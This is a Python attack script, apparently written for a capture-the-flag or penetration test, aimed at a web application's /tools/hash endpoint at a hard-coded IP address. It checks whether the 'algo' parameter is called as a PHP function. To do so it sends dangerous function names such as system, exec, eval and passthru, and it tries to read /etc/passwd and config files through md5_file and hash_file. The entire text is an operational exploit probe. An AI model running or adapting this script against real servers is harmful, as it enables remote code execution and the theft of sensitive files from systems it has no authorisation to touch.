# -*- coding: utf-8 -*-
"""If /tools/hash does $algo($s) -> dynamic function call -> RCE / file read."""
import requests, re
B = "http://110.42.47.164:32092"
S = requests.Session(); S.headers.update({"Connection": "close"})

def g(path, params=None):
    for _ in range(3):
        try:
            return S.get(B + path, params=params, timeout=20)
        except Exception:
            pass
    return None

def body(t):
    # strip the page chrome: find the "结果"/output area, fall back to whole
    t = re.sub(r"<script[\s\S]*?</script>", "", t)
    t = re.sub(r"<style[\s\S]*?</style>", "", t)
    return re.sub(r"\s+", " ", t)

CONTROL_MD5 = "900150983cd24fb0d6963f7d28e17f72"

print("=== locate output region for control")
r = g("/tools/hash", {"algo": "md5", "s": "abc"})
i = r.text.find(CONTROL_MD5)
print("idx of digest:", i)
print("context:", re.sub(r"\s+", " ", r.text[max(0, i-300):i+200]))

print("\n=== algo = dangerous function names (dynamic call test)")
CANDIDATES = [
    # hash_* variants
    "md5_file", "sha1_file", "hash_file", "hash_hmac", "hash_hmac_file", "crc32", "crypt",
    # direct dynamic-call candidates
    "system", "exec", "shell_exec", "passthru", "popen", "proc_open", "pcntl_exec",
    "assert", "eval", "create_function", "call_user_func", "call_user_func_array",
    "phpinfo", "php_uname", "getenv", "posix_getpwuid", "get_current_user",
    "file_get_contents", "readfile", "file", "show_source", "highlight_file", "highlight_string",
    "include", "require", "fopen", "glob", "scandir", "opendir", "dir",
    "print_r", "var_dump", "printf", "sprintf", "echo", "die", "exit",
    "base64_encode", "urlencode", "strrev", "strlen", "count", "array_map",
    "sys_get_temp_dir", "getcwd", "phpversion", "ini_get", "md5",
]
for a in CANDIDATES:
    r = g("/tools/hash", {"algo": a, "s": "abc"})
    if r is None:
        print("  %-22s NO RESPONSE" % a); continue
    same_as_sha256 = "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad" in r.text
    same_as_md5 = CONTROL_MD5 in r.text
    err = "Fatal error" in r.text or "Warning" in r.text
    print("  %-22s %s len=%-6d sha256fallback=%-5s md5=%-5s err=%s"
          % (a, r.status_code, len(r.content), same_as_sha256, same_as_md5, err))

print("\n=== md5_file with path payloads")
for a, p in [("md5_file", "/etc/passwd"), ("sha1_file", "/etc/passwd"),
             ("md5_file", "index.php"), ("md5_file", "/app/config.php"),
             ("hash_file", "/etc/passwd")]:
    r = g("/tools/hash", {"algo": a, "s": p})
    err = "Fatal error" in r.text or "Warning" in r.text
    msg = ""
    m = re.search(r"(Warning|Fatal error)[^<]{0,200}", r.text)
    if m:
        msg = re.sub(r"\s+", " ", m.group(0))[:180]
    print("  %-10s %-20s %s err=%-5s %s" % (a, p, r.status_code, err, msg))
